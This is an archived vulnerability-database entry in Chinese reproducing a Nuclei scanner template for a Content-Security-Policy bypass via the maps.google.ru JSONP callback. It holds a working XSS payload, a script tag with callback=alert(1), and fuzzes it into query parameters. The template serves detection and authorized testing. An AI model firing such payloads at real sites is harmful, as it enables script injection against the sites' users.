---
title: 'google-maps-ru-csp-bypass: Content-Security-Policy Bypass - Google Maps RU'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Maps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-ru-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/t2T7ZvIwvO1fhzk-R9v8IKIfPKqwKfGVj5Ovms1v4xMsArlVYm7QKJD3QLe3srOrbhqJcDWe2PjqZgJs7ioySGE1_fwWw4ge74bJKPDqX2rNT4NUOOyE6gZZ8A
references:
- https://s4e.io/tools/google-maps-ru-content-security-policy-bypass-scanner
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://content-security-policy.com/examples/google-maps/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://blog.deteact.ru/csp-bypass/
- https://csplite.com/ru/csp/svc19/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# google-maps-ru-csp-bypass: Content-Security-Policy Bypass - Google Maps RU

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t2T7ZvIwvO1fhzk-R9v8IKIfPKqwKfGVj5Ovms1v4xMsArlVYm7QKJD3QLe3srOrbhqJcDWe2PjqZgJs7ioySGE1_fwWw4ge74bJKPDqX2rNT4NUOOyE6gZZ8A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Maps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-maps-ru-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Maps RU
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-maps-ru,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_maps_ru_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://maps.google.ru/maps/api/js?sensor=false&callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_maps_ru_csp_xss == true"
# digest: 4b0a00483046022100da742035511e802547c280472d29c3e27f9e17dd3ec1b300954cfdcdc3437813022100f8153071205b5580c1ae1ce18d873e8fb6d9298c94fb25712491ced08764f13d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-maps-ru-csp-bypass-content-security-policy-bypass-google-maps-ru.yaml`](../../pocs/2025/2025_google-maps-ru-csp-bypass-content-security-policy-bypass-google-maps-ru.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-ru-csp-bypass.yaml
- https://s4e.io/tools/google-maps-ru-content-security-policy-bypass-scanner
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://content-security-policy.com/examples/google-maps/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://blog.deteact.ru/csp-bypass/
- https://csplite.com/ru/csp/svc19/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
